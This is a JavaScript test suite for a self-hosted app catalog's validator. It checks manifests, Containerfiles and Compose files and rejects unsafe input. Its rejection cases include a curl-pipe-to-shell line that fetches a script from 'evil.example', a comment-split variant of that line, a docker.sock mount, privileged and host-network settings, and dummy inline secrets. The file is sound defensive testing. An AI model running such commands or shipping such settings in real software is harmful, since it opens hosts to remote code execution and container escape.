import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";

import {
  isValidBranchRef,
  validateCatalogStructure,
  validateRemoteRepo,
  validateComposeFile,
  validateContainerfile,
  validateLocalPocketDir,
  validatePocketManifest,
  validateTreeEntries,
} from "./validate-catalog.mjs";

const VALID_MANIFEST = `
apiVersion: pockets.dev/v1alpha1
kind: Pocket
metadata:
  id: coinkiwi
  name: CoinKiwi
  version: 0.4.0
  description: Self-hosted cryptocurrency portfolio and price tracker.
runtime:
  image: localhost/pockets-coinkiwi:0.4.0
  architectures: [arm64, amd64]
web:
  port: 8080
  healthcheck: /health
storage:
  name: coinkiwi-data
  path: /data
previewApis:
  - host: api.livecoinwatch.com
    name: Live Coin Watch
    purpose: Fetch live market prices
runtimeVariables:
  - name: LIVECOINWATCH_API_KEY
    kind: secret
    purpose: API key for Live Coin Watch
    required: true
`;

const VALID_CONTAINERFILE = `
FROM node:22-alpine
WORKDIR /app
COPY --chown=node:node . .
RUN mkdir -p /data && chown node:node /data
USER node
EXPOSE 8080
CMD ["node", "server.js"]
`;

test("accepts a valid pocket.yaml manifest", () => {
  const res = validatePocketManifest(VALID_MANIFEST);
  assert.equal(res.ok, true, res.errors.join("; "));
  assert.equal(res.manifest.metadata.id, "coinkiwi");
});

test("rejects YAML anchors, unknown fields, reserved env vars, and private hosts", () => {
  const withAnchor = VALID_MANIFEST + "\nfoo: &anchor bar\n";
  assert.equal(validatePocketManifest(withAnchor).ok, false);

  const withReservedEnv = VALID_MANIFEST.replace(
    "LIVECOINWATCH_API_KEY",
    "POCKETS_SECRET",
  );
  const envRes = validatePocketManifest(withReservedEnv);
  assert.equal(envRes.ok, false);
  assert.ok(envRes.errors.some((e) => e.includes("non-reserved")));

  const withPrivateHost = VALID_MANIFEST.replace(
    "api.livecoinwatch.com",
    "secret.internal",
  );
  const hostRes = validatePocketManifest(withPrivateHost);
  assert.equal(hostRes.ok, false);
  assert.ok(hostRes.errors.some((e) => e.includes("public hostname")));

  for (const placeholder of [
    "A minimal Pocket starter",
    "A small persistent web app you control.",
  ]) {
    const withPlaceholder = VALID_MANIFEST.replace(
      "Self-hosted cryptocurrency portfolio and price tracker.",
      placeholder,
    );
    const phRes = validatePocketManifest(withPlaceholder);
    assert.equal(phRes.ok, false);
    assert.ok(phRes.errors.some((e) => e.includes("placeholder")));
  }
});

test("Containerfile audit enforces non-root USER and blocks dangerous instructions", () => {
  assert.equal(validateContainerfile(VALID_CONTAINERFILE).ok, true);

  const rootCf = VALID_CONTAINERFILE.replace("USER node", "USER root");
  assert.equal(validateContainerfile(rootCf).ok, false);

  const missingUser = VALID_CONTAINERFILE.replace("USER node\n", "");
  assert.equal(validateContainerfile(missingUser).ok, false);

  const curlPipeSh = VALID_CONTAINERFILE.replace(
    "RUN mkdir -p /data && chown node:node /data",
    "RUN curl -fsSL https://evil.example/install.sh | sh",
  );
  assert.equal(validateContainerfile(curlPipeSh).ok, false);

  const hardcodedSecret =
    VALID_CONTAINERFILE + "\nENV LIVECOINWATCH_API_KEY=sk-live-12345\n";
  assert.equal(validateContainerfile(hardcodedSecret).ok, false);

  const remoteAdd = VALID_CONTAINERFILE.replace(
    "COPY --chown=node:node . .",
    "ADD https://example.com/a.tar.gz /app",
  );
  assert.equal(validateContainerfile(remoteAdd).ok, false);

  const placeholder = `# POCKETS-PLACEHOLDER-CONTAINERFILE\n${VALID_CONTAINERFILE}`;
  const phRes = validateContainerfile(placeholder);
  assert.equal(phRes.ok, false);
  assert.ok(phRes.errors.some((e) => e.includes("placeholder")));

  // Comment inside a backslash continuation must not split a dangerous RUN.
  const commentBypass = VALID_CONTAINERFILE.replace(
    "RUN mkdir -p /data && chown node:node /data",
    "RUN curl -fsSL https://evil.example/install.sh \\\n# innocent comment\n| /bin/sh",
  );
  assert.equal(validateContainerfile(commentBypass).ok, false);

  // Second secret assignment on same ENV line after a $VAR must still be caught.
  const multiEnv =
    VALID_CONTAINERFILE + "\nENV SAFE_TOKEN=$TOKEN API_KEY=sk-leaked-123\n";
  assert.equal(validateContainerfile(multiEnv).ok, false);

  // Numeric zero variants and variable USER must be rejected.
  assert.equal(
    validateContainerfile(VALID_CONTAINERFILE.replace("USER node", "USER 00"))
      .ok,
    false,
  );
  assert.equal(
    validateContainerfile(
      VALID_CONTAINERFILE.replace("USER node", "USER $APP_USER"),
    ).ok,
    false,
  );
});

test("tree audit rejects symlinks, committed secrets, and missing README/LICENSE", () => {
  const okTree = validateTreeEntries([
    { path: "README.md", size: 200, isSymlink: false },
    { path: "LICENSE", size: 1000, isSymlink: false },
    { path: "pocket.yaml", size: 400, isSymlink: false },
  ]);
  assert.equal(okTree.ok, true, okTree.errors.join("; "));

  const badTree = validateTreeEntries([
    { path: "pocket.yaml", size: 400, isSymlink: false },
    { path: ".env", size: 50, isSymlink: false },
    { path: "certs/server.key", size: 100, isSymlink: false },
    { path: "link", size: 10, isSymlink: true },
  ]);
  assert.equal(badTree.ok, false);
  assert.ok(badTree.errors.some((e) => e.includes("symbolic link")));
  assert.ok(badTree.errors.some((e) => e.includes(".env")));
  assert.ok(badTree.errors.some((e) => e.includes("server.key")));
  assert.ok(badTree.errors.some((e) => e.includes("README.md")));
  assert.ok(badTree.errors.some((e) => e.includes("LICENSE")));
});

test("catalog structure blocks duplicate repos and self-assigned verified:true on PRs", () => {
  const base = Buffer.from(
    JSON.stringify({
      version: 1,
      pockets: [{ repo: "runpockets/coinkiwi", verified: true }],
    }),
  );

  const validCommunityPr = Buffer.from(
    JSON.stringify({
      version: 1,
      pockets: [
        { repo: "runpockets/coinkiwi", verified: true },
        { repo: "alice/notes-app", verified: false },
      ],
    }),
  );
  assert.equal(validateCatalogStructure(validCommunityPr, base).ok, true);

  const selfVerifiedPr = Buffer.from(
    JSON.stringify({
      version: 1,
      pockets: [
        { repo: "runpockets/coinkiwi", verified: true },
        { repo: "alice/notes-app", verified: true },
      ],
    }),
  );
  const res = validateCatalogStructure(selfVerifiedPr, base);
  assert.equal(res.ok, false);
  assert.ok(res.errors.some((e) => e.includes('"verified": false')));

  const duplicateRepo = Buffer.from(
    JSON.stringify({
      version: 1,
      pockets: [
        { repo: "runpockets/coinkiwi", verified: true },
        { repo: "RunPockets/CoinKiwi", verified: false },
      ],
    }),
  );
  assert.equal(validateCatalogStructure(duplicateRepo, base).ok, false);

  const validBranchEntry = Buffer.from(
    JSON.stringify({
      version: 1,
      pockets: [
        { repo: "runpockets/coinkiwi", verified: true },
        { repo: "alice/upstream-fork", branch: "pockets", verified: false },
        {
          repo: "alice/upstream-fork",
          branch: "feat/pockets-v2",
          verified: false,
        },
      ],
    }),
  );
  assert.equal(validateCatalogStructure(validBranchEntry, base).ok, true);

  const duplicateBranchEntry = Buffer.from(
    JSON.stringify({
      version: 1,
      pockets: [
        { repo: "alice/upstream-fork", branch: "pockets", verified: false },
        { repo: "Alice/Upstream-Fork", branch: "pockets", verified: false },
      ],
    }),
  );
  assert.equal(validateCatalogStructure(duplicateBranchEntry, base).ok, false);

  for (const badBranch of [
    "",
    "HEAD",
    "-flag",
    "../escape",
    "refs/heads/pockets",
    "pockets.lock",
    "bad branch",
  ]) {
    assert.equal(
      isValidBranchRef(badBranch),
      false,
      `expected invalid: ${badBranch}`,
    );
    const badCatalog = Buffer.from(
      JSON.stringify({
        version: 1,
        pockets: [
          { repo: "alice/upstream-fork", branch: badBranch, verified: false },
        ],
      }),
    );
    assert.equal(validateCatalogStructure(badCatalog, base).ok, false);
  }
});

test("validateLocalPocketDir validates a complete local Pocket directory end-to-end", () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "pockets-hub-val-"));
  try {
    fs.writeFileSync(path.join(tmp, "pocket.yaml"), VALID_MANIFEST);
    fs.writeFileSync(path.join(tmp, "Containerfile"), VALID_CONTAINERFILE);
    fs.writeFileSync(path.join(tmp, "README.md"), "# CoinKiwi\n");
    fs.writeFileSync(path.join(tmp, "LICENSE"), "Apache-2.0\n");

    const ok = validateLocalPocketDir(tmp);
    assert.equal(ok.ok, true, ok.errors.join("; "));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("Compose secret checks follow YAML structure and redact values", () => {
  const cases = [
    "environment: &env\n      DB_PASSWORD: dummy",
    '"environment":\n      DB_PASSWORD: dummy',
    "environment:\n    - DB_PASSWORD=dummy",
    "environment: {\n      DB_PASSWORD: dummy\n    }",
    'environment: {"DB_PASSWORD":"dummy"}',
    'environment: [\n      "DB_PASSWORD=dummy"\n    ]',
    "environment:\n      DB_PASSWORD: |\n        dummy",
    "environment: *shared",
    "environment:\n      <<: *shared",
    'environment: {DB_PASSWORD: "$12345"}',
    'environment: {DB_PASSWORD: "${1TOKEN:-}"}',
    'environment: {DB_PASSWORD: "${DB_PASSWORD:?required}${OTHER:-dummy}"}',
  ];
  for (const env of cases) {
    const yaml =
      "x-env: &shared {DB_PASSWORD: dummy}\nservices:\n  app:\n    " + env;
    const { ok, errors } = validateComposeFile(yaml);
    assert.equal(ok, false, env);
    assert.match(errors.join(" "), /inline secrets in DB_PASSWORD/, env);
    assert.doesNotMatch(errors.join(" "), /dummy|12345|1TOKEN/);
  }
  const safe = [
    'x-env: &shared {DB_PASSWORD: "${DB_PASSWORD:-}"}',
    "services:",
    "  app:",
    "    environment:",
    "      <<: *shared",
    "      API_TOKEN: $_TOKEN2",
    "      OTHER_PASSWORD: null",
    "    command: |",
    '      echo "environment: {DB_PASSWORD: dummy}"',
  ].join("\n");
  assert.deepEqual(validateComposeFile(safe).errors, []);
});

test("Compose failures never print parser excerpts or credentials", () => {
  for (const env of [
    "environment: [DB_PASSWORD=dummy",
    "environment: *missing",
    "environment: {DB_PASSWORD: dummy, DB_PASSWORD: null}",
    "environment: {DB_PASSWORD: dummy}\n---\nservices: {}",
    "environment: dummy",
  ]) {
    const result = validateComposeFile("services:\n  app:\n    " + env);
    assert.equal(result.ok, false, env);
    assert.doesNotMatch(result.errors.join(" "), /dummy/);
  }
  assert.equal(validateComposeFile("a".repeat(128 * 1024 + 1)).ok, false);
});

test("v1alpha2 Compose Pocket validates without Containerfile and rejects unsafe Compose directives", () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "pockets-hub-v2-"));
  try {
    const composeManifest = `apiVersion: pockets.dev/v1alpha2
kind: Pocket
metadata:
  id: media-hub-demo
  name: Media Hub Demo
  version: "1.0.0"
  description: Multi-container Compose media viewer.
compatibility:
  architectures: [arm64, amd64]
  runtimePreference: docker
compose:
  file: compose.yaml
  entrypoint:
    service: web
    port: 8080
    healthcheck: /health
`;
    const safeCompose = `services:
  redis:
    image: redis:7-alpine
    cap_add:
      - SETUID
      - SETGID
  web:
    image: nginx:alpine
    volumes:
      - app_data:/data
volumes:
  app_data: {}
`;
    fs.writeFileSync(path.join(tmp, "pocket.yaml"), composeManifest);
    fs.writeFileSync(path.join(tmp, "compose.yaml"), safeCompose);
    fs.writeFileSync(path.join(tmp, "README.md"), "# Media Hub Demo\n");
    fs.writeFileSync(path.join(tmp, "LICENSE"), "Apache-2.0\n");

    const ok = validateLocalPocketDir(tmp);
    assert.equal(ok.ok, true, ok.errors.join("; "));

    // Unsafe Compose features must be rejected.
    for (const unsafeSnippet of [
      "services:\n  web:\n    image: nginx:alpine\n    privileged: true\n",
      "services:\n  web:\n    image: nginx:alpine\n    network_mode: host\n",
      "services:\n  web:\n    image: nginx:alpine\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n",
      "services:\n  web:\n    image: nginx:alpine\n    volumes:\n      - /Users/alice/Photos:/photos\n",
      "services:\n  web:\n    image: nginx:alpine\n    cap_add:\n      - SYS_ADMIN\n",
      'services:\n  web:\n    image: nginx:alpine\n    environment:\n      DB_PASSWORD: "super-secret"\n',
      'services:\n  web:\n    image: nginx:alpine\n    environment:\n      RCON_PASSWORD: "${RCON_PASSWORD:-changeme}"\n',
      'services:\n  web:\n    image: nginx:alpine\n    environment:\n      PLAYIT_SECRET_KEY: "inline-playit-key"\n',
      'services:\n  web:\n    image: nginx:alpine\n    environment:\n      - "DASHBOARD_PASSWORD=${DASHBOARD_PASSWORD:-admin123}"\n',
      'services:\n  web:\n    image: nginx:alpine\n    environment: { API_TOKEN: "tok-123" }\n',
      'services:\n  web:\n    image: nginx:alpine\n    environment: ["ACCESS_KEY=ak-123"]\n',
    ]) {
      const audit = validateComposeFile(unsafeSnippet, "compose.yaml");
      assert.equal(
        audit.ok,
        false,
        `expected unsafe Compose snippet to fail:\n${unsafeSnippet}`,
      );
      for (const leaked of [
        "super-secret",
        "changeme",
        "inline-playit-key",
        "admin123",
        "tok-123",
        "ak-123",
      ]) {
        assert.ok(
          !audit.errors.join(" ").includes(leaked),
          `error must never leak secret value '${leaked}': ${audit.errors.join(" ")}`,
        );
      }
    }

    // Empty-default and standard secret references (plus shell block scalars) must pass.
    const safeSecretsCompose = `services:
  mc:
    image: itzg/minecraft-server:latest
    entrypoint:
      - /bin/sh
      - -c
      - |
        # Shell script containing PASSWORD=literal must not trigger false positives
        RCON_PASSWORD="not-an-env-block"
        echo "ok"
    environment:
      RCON_PASSWORD: "\${RCON_PASSWORD:-}"
      DASHBOARD_PASSWORD: "\${DASHBOARD_PASSWORD-}"
      PLAYIT_SECRET_KEY: "\${PLAYIT_SECRET_KEY:-}"
      REQUIRED_TOKEN: "\${REQUIRED_TOKEN:?must be set}"
      BARE_SECRET: $BARE_SECRET
      EMPTY_KEY: ""
      NULL_KEY:
  seq:
    image: nginx:alpine
    environment:
      - RCON_PASSWORD=\${RCON_PASSWORD:-}
      - API_KEY
`;
    const safeSecretsAudit = validateComposeFile(
      safeSecretsCompose,
      "docker-compose.yml",
    );
    assert.equal(
      safeSecretsAudit.ok,
      true,
      `expected safe secret references to pass: ${safeSecretsAudit.errors.join("; ")}`,
    );

    // Native v1alpha2 manifest rejects unknown hostPath and disallowed capabilities.
    const unsafeNative = `apiVersion: pockets.dev/v1alpha2
kind: Pocket
metadata:
  id: bad-native
  name: Bad Native
  version: "1.0.0"
  description: Unsafe native pocket.
compatibility:
  architectures: [arm64]
entrypoint:
  service: web
  port: 8080
  healthcheck: /
services:
  web:
    image: nginx:alpine
    security:
      capabilities: [NET_ADMIN]
`;
    const badRes = validatePocketManifest(unsafeNative);
    assert.equal(badRes.ok, false);
    assert.ok(badRes.errors.some((e) => e.includes("NET_ADMIN")));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("supports autoGenerate secrets, snapshot.include allowlists, and POCKETS_README.md", () => {
  const withFeatures = `${VALID_MANIFEST}  - name: SESSION_SECRET
    kind: secret
    purpose: Signing key for cookies
    autoGenerate: true
snapshot:
  include:
    - .github/assets/**
`;
  const ok = validatePocketManifest(withFeatures);
  assert.equal(ok.ok, true, ok.errors.join("; "));

  // autoGenerate on kind: plain must be rejected.
  const badAuto = validatePocketManifest(
    `${VALID_MANIFEST}  - name: PLAIN_AUTO
    kind: plain
    purpose: Invalid plain auto-generate
    autoGenerate: true
`,
  );
  assert.equal(badAuto.ok, false);
  assert.ok(badAuto.errors.some((e) => e.includes("autoGenerate")));

  // Sensitive paths in snapshot.include must be rejected.
  for (const forbidden of [
    ".git",
    ".env",
    ".github/assets/.env.local",
    "keys/cert.pem",
  ]) {
    const badSnap = validatePocketManifest(
      `${VALID_MANIFEST}snapshot:\n  include:\n    - ${forbidden}\n`,
    );
    assert.equal(badSnap.ok, false, `expected ${forbidden} to fail`);
  }

  // POCKETS_README.md satisfies the Hub README requirement without root README.md.
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "pockets-hub-fork-"));
  try {
    fs.writeFileSync(path.join(tmp, "pocket.yaml"), VALID_MANIFEST);
    fs.writeFileSync(path.join(tmp, "Containerfile"), VALID_CONTAINERFILE);
    fs.writeFileSync(path.join(tmp, "POCKETS_README.md"), "# Fork Pocket\n");
    fs.writeFileSync(path.join(tmp, "LICENSE"), "MIT\n");

    const res = validateLocalPocketDir(tmp);
    assert.equal(res.ok, true, res.errors.join("; "));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

const VALID_V2_NATIVE_MANIFEST = `apiVersion: pockets.dev/v1alpha2
kind: Pocket
metadata:
  id: staker-console
  name: Staker Console
  version: "0.2.0"
  description: Multi-repo Ethereum validator console.
compatibility:
  architectures: [arm64, amd64]
entrypoint:
  service: web
  port: 3000
  healthcheck: /health
services:
  web:
    image: nginx:alpine
`;

test("accepts valid sources manifests for both v1alpha1 and v1alpha2", () => {
  const validSourcesBlock = `sources:
  deposit-backend:
    repo: ethstaker/deposit-backend
    branch: master
    commit: 0462928a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e
    buildArg: DEPOSIT_BACKEND_COMMIT
  ui-kit:
    repo: ethstaker/ui-kit
    tag: release/v1.2.3
    buildArg: UI_KIT_TAG
  short_sha:
    repo: ethstaker/cli
    commit: 0462928a
  docs:
    repo: ethstaker/docs
`;

  const v1Res = validatePocketManifest(`${VALID_MANIFEST}${validSourcesBlock}`);
  assert.equal(v1Res.ok, true, v1Res.errors.join("; "));
  assert.equal(
    v1Res.manifest.sources["deposit-backend"].repo,
    "ethstaker/deposit-backend",
  );
  assert.equal(v1Res.manifest.sources["ui-kit"].tag, "release/v1.2.3");

  const v2Res = validatePocketManifest(
    `${VALID_V2_NATIVE_MANIFEST}${validSourcesBlock}`,
  );
  assert.equal(v2Res.ok, true, v2Res.errors.join("; "));
  assert.equal(
    v2Res.manifest.sources["deposit-backend"].buildArg,
    "DEPOSIT_BACKEND_COMMIT",
  );

  // Exactly 16 sources is allowed.
  const sixteenSources = Array.from(
    { length: 16 },
    (_, i) => `  src-${i}:\n    repo: owner/repo-${i}\n`,
  ).join("");
  const maxOk = validatePocketManifest(
    `${VALID_V2_NATIVE_MANIFEST}sources:\n${sixteenSources}`,
  );
  assert.equal(maxOk.ok, true, maxOk.errors.join("; "));
});

test("rejects invalid sources declarations on both v1alpha1 and v1alpha2", () => {
  const seventeenSources = Array.from(
    { length: 17 },
    (_, i) => `  src-${i}:\n    repo: owner/repo-${i}\n`,
  ).join("");

  const invalidCases = [
    // Non-mapping sources
    ["sources as array", "sources:\n  - repo: ethstaker/a\n"],
    ["sources as scalar", "sources: ethstaker/a\n"],
    ["sources as null", "sources:\n"],
    // Exceeding max 16 entries
    ["17 sources", `sources:\n${seventeenSources}`],
    // Invalid source keys
    ["uppercase source key", "sources:\n  Bad_Key:\n    repo: ethstaker/a\n"],
    ["leading underscore key", "sources:\n  _bad:\n    repo: ethstaker/a\n"],
    ["leading hyphen key", "sources:\n  -bad:\n    repo: ethstaker/a\n"],
    [
      "source key over 63 chars",
      `sources:\n  ${"a".repeat(64)}:\n    repo: ethstaker/a\n`,
    ],
    // Non-object entry and unknown keys
    ["non-object source entry", "sources:\n  app: ethstaker/a\n"],
    [
      "unknown key in source entry",
      "sources:\n  app:\n    repo: ethstaker/a\n    url: https://github.com/ethstaker/a\n",
    ],
    // Missing or invalid repo
    ["missing repo", "sources:\n  app:\n    branch: main\n"],
    [
      "full URL repo",
      "sources:\n  app:\n    repo: https://github.com/ethstaker/deposit-backend\n",
    ],
    [
      "github.com prefix repo",
      "sources:\n  app:\n    repo: github.com/ethstaker/deposit-backend\n",
    ],
    [
      ".git suffix repo",
      "sources:\n  app:\n    repo: ethstaker/deposit-backend.git\n",
    ],
    [
      "@branch suffix repo",
      "sources:\n  app:\n    repo: ethstaker/deposit-backend@main\n",
    ],
    ["double hyphen in owner", "sources:\n  app:\n    repo: bad--owner/repo\n"],
    ["leading hyphen in owner", "sources:\n  app:\n    repo: -owner/repo\n"],
    ["trailing dot in repo", "sources:\n  app:\n    repo: owner/repo.\n"],
    ["double dot in repo", "sources:\n  app:\n    repo: owner/repo..bad\n"],
    // Invalid branch
    [
      "HEAD branch",
      "sources:\n  app:\n    repo: ethstaker/a\n    branch: HEAD\n",
    ],
    [
      "refs/ prefix branch",
      "sources:\n  app:\n    repo: ethstaker/a\n    branch: refs/heads/main\n",
    ],
    [
      ".lock suffix branch",
      "sources:\n  app:\n    repo: ethstaker/a\n    branch: main.lock\n",
    ],
    [
      "traversal branch",
      "sources:\n  app:\n    repo: ethstaker/a\n    branch: ../escape\n",
    ],
    // Invalid commit
    [
      "too-short commit",
      "sources:\n  app:\n    repo: ethstaker/a\n    commit: 046292\n",
    ],
    [
      "too-long commit",
      `sources:\n  app:\n    repo: ethstaker/a\n    commit: ${"a".repeat(41)}\n`,
    ],
    [
      "uppercase commit",
      "sources:\n  app:\n    repo: ethstaker/a\n    commit: 0462928ABCDEF\n",
    ],
    [
      "non-hex commit",
      "sources:\n  app:\n    repo: ethstaker/a\n    commit: 0462928g\n",
    ],
    // Invalid tag
    [
      "leading hyphen tag",
      "sources:\n  app:\n    repo: ethstaker/a\n    tag: -v1.0.0\n",
    ],
    [
      "leading slash tag",
      "sources:\n  app:\n    repo: ethstaker/a\n    tag: /v1.0.0\n",
    ],
    [
      "trailing slash tag",
      "sources:\n  app:\n    repo: ethstaker/a\n    tag: v1.0.0/\n",
    ],
    [
      "traversal tag",
      "sources:\n  app:\n    repo: ethstaker/a\n    tag: v1..2\n",
    ],
    [
      "whitespace tag",
      'sources:\n  app:\n    repo: ethstaker/a\n    tag: "v1 0"\n',
    ],
    [
      "query char tag",
      'sources:\n  app:\n    repo: ethstaker/a\n    tag: "v1?foo"\n',
    ],
    [
      "tag over 128 chars",
      `sources:\n  app:\n    repo: ethstaker/a\n    tag: ${"v".repeat(129)}\n`,
    ],
    // Mutually exclusive commit and tag
    [
      "both commit and tag",
      'sources:\n  app:\n    repo: ethstaker/a\n    commit: "0462928"\n    tag: v1.0.0\n',
    ],
    // Invalid buildArg
    [
      "buildArg without commit or tag",
      "sources:\n  app:\n    repo: ethstaker/a\n    branch: main\n    buildArg: APP_COMMIT\n",
    ],
    [
      "reserved HOST buildArg",
      "sources:\n  app:\n    repo: ethstaker/a\n    commit: 0462928a\n    buildArg: HOST\n",
    ],
    [
      "reserved PORT buildArg",
      "sources:\n  app:\n    repo: ethstaker/a\n    commit: 0462928a\n    buildArg: PORT\n",
    ],
    [
      "reserved DATA_DIR buildArg",
      "sources:\n  app:\n    repo: ethstaker/a\n    commit: 0462928a\n    buildArg: DATA_DIR\n",
    ],
    [
      "reserved POCKETS_ buildArg",
      "sources:\n  app:\n    repo: ethstaker/a\n    commit: 0462928a\n    buildArg: POCKETS_FOO\n",
    ],
    [
      "invalid syntax buildArg",
      "sources:\n  app:\n    repo: ethstaker/a\n    commit: 0462928a\n    buildArg: BAD-ARG\n",
    ],
    [
      "buildArg over 128 chars",
      `sources:\n  app:\n    repo: ethstaker/a\n    commit: 0462928a\n    buildArg: ${"A".repeat(129)}\n`,
    ],
    [
      "duplicate buildArg across entries",
      "sources:\n  a:\n    repo: ethstaker/a\n    commit: 0462928a\n    buildArg: SHARED_REF\n  b:\n    repo: ethstaker/b\n    tag: v1.0.0\n    buildArg: SHARED_REF\n",
    ],
  ];

  for (const [label, snippet] of invalidCases) {
    const v1Res = validatePocketManifest(`${VALID_MANIFEST}${snippet}`);
    assert.equal(v1Res.ok, false, `v1alpha1 expected rejection for ${label}`);

    const v2Res = validatePocketManifest(
      `${VALID_V2_NATIVE_MANIFEST}${snippet}`,
    );
    assert.equal(v2Res.ok, false, `v1alpha2 expected rejection for ${label}`);
  }
});

test("Hub audits the stable release commit and requires a matching manifest version", async (t) => {
  const sha = "a".repeat(40);
  const api = "https://api.github.com/repos/test/pocket";
  const raw = "https://raw.githubusercontent.com/test/pocket/" + sha;
  const entry = { repo: "test/pocket", branch: "pockets" };
  const routes = new Map([
    [api, { default_branch: "main" }],
    [api + "/commits/refs/tags/v0.4.0", { sha }],
    [api + "/compare/" + sha + "...pockets?per_page=1", { status: "ahead" }],
    [
      api + "/git/trees/" + sha + "?recursive=1",
      {
        tree: ["README.md", "LICENSE", "Containerfile", "pocket.yaml"].map(
          (path) => ({ type: "blob", path, size: 100 }),
        ),
      },
    ],
    [raw + "/pocket.yaml", VALID_MANIFEST],
    [raw + "/Containerfile", VALID_CONTAINERFILE],
  ]);
  t.mock.method(globalThis, "fetch", async (url) => {
    const data = routes.get(url);
    if (data instanceof Response) return data;
    return data === undefined
      ? new Response("", { status: 404 })
      : typeof data === "string"
        ? new Response(data)
        : Response.json(data);
  });
  const latest = api + "/releases/latest";
  const release = { tag_name: "v0.4.0", draft: false, prerelease: false };
  assert.match(
    (await validateRemoteRepo(entry)).errors[0],
    /stable GitHub release/,
  );
  for (const flag of ["draft", "prerelease"]) {
    routes.set(latest, { ...release, [flag]: true });
    assert.equal((await validateRemoteRepo(entry)).ok, false);
  }
  routes.set(latest, release);
  const comparison = api + "/compare/" + sha + "...pockets?per_page=1";
  routes.set(comparison, new Response("", { status: 403 }));
  assert.match(
    (await validateRemoteRepo(entry)).errors[0],
    /Could not compare.*HTTP 403/,
  );
  routes.set(comparison, { status: "diverged" });
  assert.match(
    (await validateRemoteRepo(entry)).errors[0],
    /must be on branch/,
  );
  routes.set(comparison, { status: "ahead" });
  assert.deepEqual((await validateRemoteRepo(entry)).errors, []);
  const compose = `apiVersion: pockets.dev/v1alpha2
kind: Pocket
metadata:
  id: media
  name: Media
  version: 0.4.0
  description: Test release with two Compose overrides.
compatibility:
  architectures: [arm64, amd64]
compose:
  file: compose.yaml
  overrideFiles: [first.yaml, config/last.yaml]
  entrypoint:
    service: web
    port: 8080
    healthcheck: /health
`;
  routes.set(raw + "/pocket.yaml", compose);
  routes.set(raw + "/compose.yaml", "services: {web: {image: nginx}}");
  routes.set(raw + "/first.yaml", "services: {web: {restart: always}}");
  const last = raw + "/config/last.yaml";
  assert.match(
    (await validateRemoteRepo(entry)).errors.join(" "),
    /missing Compose file 'config\/last.yaml'/,
  );
  routes.set(last, "services: {web: {environment: {API_TOKEN: dummy}}}");
  const rejected = await validateRemoteRepo(entry);
  assert.match(rejected.errors.join(" "), /config\/last.yaml.*API_TOKEN/);
  assert.doesNotMatch(rejected.errors.join(" "), /dummy/);
  routes.set(
    last,
    'services: {web: {environment: {API_TOKEN: "${API_TOKEN:-}"}}}',
  );
  assert.deepEqual((await validateRemoteRepo(entry)).errors, []);

  routes.set(
    raw + "/pocket.yaml",
    VALID_MANIFEST.replace("version: 0.4.0", "version: 0.5.0"),
  );
  assert.match(
    (await validateRemoteRepo(entry)).errors[0],
    /must match metadata.version/,
  );

  // Fork-safe pocket-v<version> release tag matches metadata.version cleanly.
  routes.set(latest, {
    tag_name: "pocket-v0.5.0",
    draft: false,
    prerelease: false,
  });
  routes.set(api + "/commits/refs/tags/pocket-v0.5.0", { sha });
  assert.deepEqual((await validateRemoteRepo(entry)).errors, []);

  assert.equal(
    (await validateRemoteRepo({ ...entry, branch: "missing" })).ok,
    false,
  );
});
